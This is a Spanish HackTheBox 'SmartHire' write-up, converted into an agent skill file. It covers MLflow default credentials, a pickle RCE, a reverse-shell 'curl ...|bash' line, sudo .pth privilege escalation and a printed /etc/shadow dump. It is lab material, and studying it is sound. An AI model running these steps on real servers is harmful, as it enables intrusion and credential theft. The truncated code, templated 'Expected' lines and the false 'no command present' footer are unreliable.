---
id: challenge-hackthebox-smarthire-sckull-blog-931575
name: HackTheBox - SmartHire - sckull - Blog
description: > Source: https://sckull.github.io/posts/smarthire/ # HackTheBox - SmartHire [sckull](https://sckull.github.io/about/) · September 26, 2026 · 3 min read ·
category: web
triggers: [hackthebox - smarthire - sckull - blog, web, hackthebox, smarthire, sckull, blog]
tools: [curl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-540265e225da
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HackTheBox - SmartHire - sckull - Blog

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-540265e225da.json` (`TECH-D0FBA9F27D00C8D3`)
**Source validation:** `imported`

## When to use

- HackTheBox - SmartHire - sckull - Blog
- web

## Steps

### 1. Informacion de la Maquina

SmartHire expone una plataforma que utiliza un modelo de inteligencia artificial para analisis y entrenamiento. Se descubrio mlflow configurado con credenciales por default, esto permitio explotar una vulnerabilidad RCE a traves de la creacion de un modelo. Finalmente se escalaron privilegios a traves de un archivo PTH. [SmartHire](https://app.hackthebox.com/machines/897) DificultadMEDIO OSLinux Fecha de Salida2026-05-16 Maker[redtrib3](https://app.hackthebox.com/users/409987) First User Blood[Ap4sh](https://app.hackthebox.com/users/377742) (0H 6M 42S) First Root Blood[Ap4sh](https://app.hackthebox.com/users/377742) (0H 7M 28S) Rated Difficulty Machine Matrix

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Recon

### nmap `nmap` muestra multiples puertos abiertos: http (80) y ssh (22). bash 1# Nmap 7.99 scan initiated Sat May 16 18:32:51 2026 as: /usr/lib/nmap/nmap --privileged -p22,80 -sV -sC -oN nmap_scan 10.129.190.246 2Nmap scan report for 10.129.190.246 3Host is up (0.24s latency). 4 5PORT STATE SERVICE VERSION 622/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0) 7| ssh-hostkey: 8| 256 41:3c:e3:bb:88:70:99:7f:b8:96:59:48:9b:85:98:69 (ECDSA) 9|_ 256 d5:9d:fd:6b:be:d8:39:6f:3f:43:ab:0e:f6:3e:22:db (ED25519) 1080/tcp open http nginx 1.18.0 (Ubuntu) 11|_http-server-header: nginx/1.18.0 (Ubuntu) 12|_http-title: Did not follow redirect to http://smarthire.htb/ 13Service Info:

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. Hiring Model

Al registrar e ingresar con un nuevo usuario, nos muestra un dashboard. En este existen dos “Actions”: el primero un Modelo de Entrenamiento basado en archivos CSV con una estructura definida. El segundo realiza una prediccion de un curriculum, basado en un archivo CSV definido. Tomamos el ejemplo de entrenamiento para crear un modelo. Los datos de ejemplo de un CV muestran el puntaje dado con el modelo anterior.

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. MLFlow

Las credenciales por [default](https://mlflow.org/docs/latest/self-hosting/security/basic-http-auth/#admin-users) (admin/password) permiten el acceso al dashboard de MLFlow, se indica la version `2.14.1`. ### Remote Code Execution Existe una [vulnerabilidad](https://huntr.com/bounties/ddd4584d-7495-44d1-9f62-61b5b7c4544e) que permite la ejecucion remota de comandos a traves de la creacion de un nuevo modelo con pickle, mlflow lo carga y deserializa el modelo sin ningun tipo de advertencia. Modificamos el PoC para agregar el modelo a utilizar, comando y las credenciales por default basados en la [documentacion](https://mlflow.org/docs/latest/api_reference/python_api/mlflow.html). python 1impo

**Expected:** Section objective confirmed; continue to the next documented step.

### 5. User - svcweb

Nuevamente ejecutamos el PoC esta vez para una shell inversa con [shells](https://github.com/sckull/shells). Logrando el acceso como svcweb y la lectura de `user.txt`. bash 1# Reverse shell: 2# uv run rce_model.py sckull.inc-2ba07e8970de-model 'curl 10.10.14.4:8000/10.10.14.4:1335|bash' 3❯ rlwrap nc -lvp 1335 4listening on [any] 1335 ... 5connect to [10.10.14.4] from smarthire.htb [10.129.190.246] 52538 6/bin/sh: 0: can't access tty; job control turned off 7$ whoami;id;pwd 8svcweb 9uid=1000(svcweb) gid=1000(svcweb) groups=1000(svcweb),1001(mlflowweb),1002(devs) 10/var/www/smarthire.htb 11$ ls 12user.txt 13$ cat user.txt 145971a2ecd8f3caad1d857fd48f9bdbc8 15$

**Expected:** Section objective confirmed; continue to the next documented step.

### 6. Privesc

Observamos que el usuario puede ejecutar `mlflowctl.py` como root. bash 1$ sudo -l -l 2Matching Defaults entries for svcweb on smarthire: 3 env_reset, 4 secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, 5 use_pty 6 7User svcweb may run the following commands on smarthire: 8 9Sudoers entry: 10 RunAsUsers: root 11 Options: !authenticate 12 Commands: 13 /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py * 14$ El script toma los plugins en `plugins/`, y utiliza [addsitedir](https://docs.python.org/es/3.10/library/site.html#site.addsitedir) para agregar las rutas y procesa los archivos `.pth`. python 1#!/usr/bin/env python3 2""" 3MLFLOW-CTL: Operational interface

**Expected:** Section objective confirmed; continue to the next documented step.

### 7. Loot

### Dump Hashes Realizamos la lectura del archivo `/etc/shadow`. bash 1cat /etc/shadow 2root:$y$j9T$aK2bbvaNoSx6f5u9MgO04.$hFnfmmpEYPf0TrFuI52M5e2F83LYJqobGDjrXNSg9J5:20348:0:99999:7::: 3daemon:*:19977:0:99999:7::: 4bin:*:19977:0:99999:7::: 5sys:*:19977:0:99999:7::: 6sync:*:19977:0:99999:7::: 7games:*:19977:0:99999:7::: 8man:*:19977:0:99999:7::: 9lp:*:19977:0:99999:7::: 10mail:*:19977:0:99999:7::: 11news:*:19977:0:99999:7::: 12uucp:*:19977:0:99999:7::: 13proxy:*:19977:0:99999:7::: 14www-data:*:19977:0:99999:7::: 15backup:*:19977:0:99999:7::: 16list:*:19977:0:99999:7::: 17irc:*:19977:0:99999:7::: 18gnats:*:19977:0:99999:7::: 19nobody:*:19977:0:99999:7::: 20_apt:*:19977:0:99999:7::: 21systemd-

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
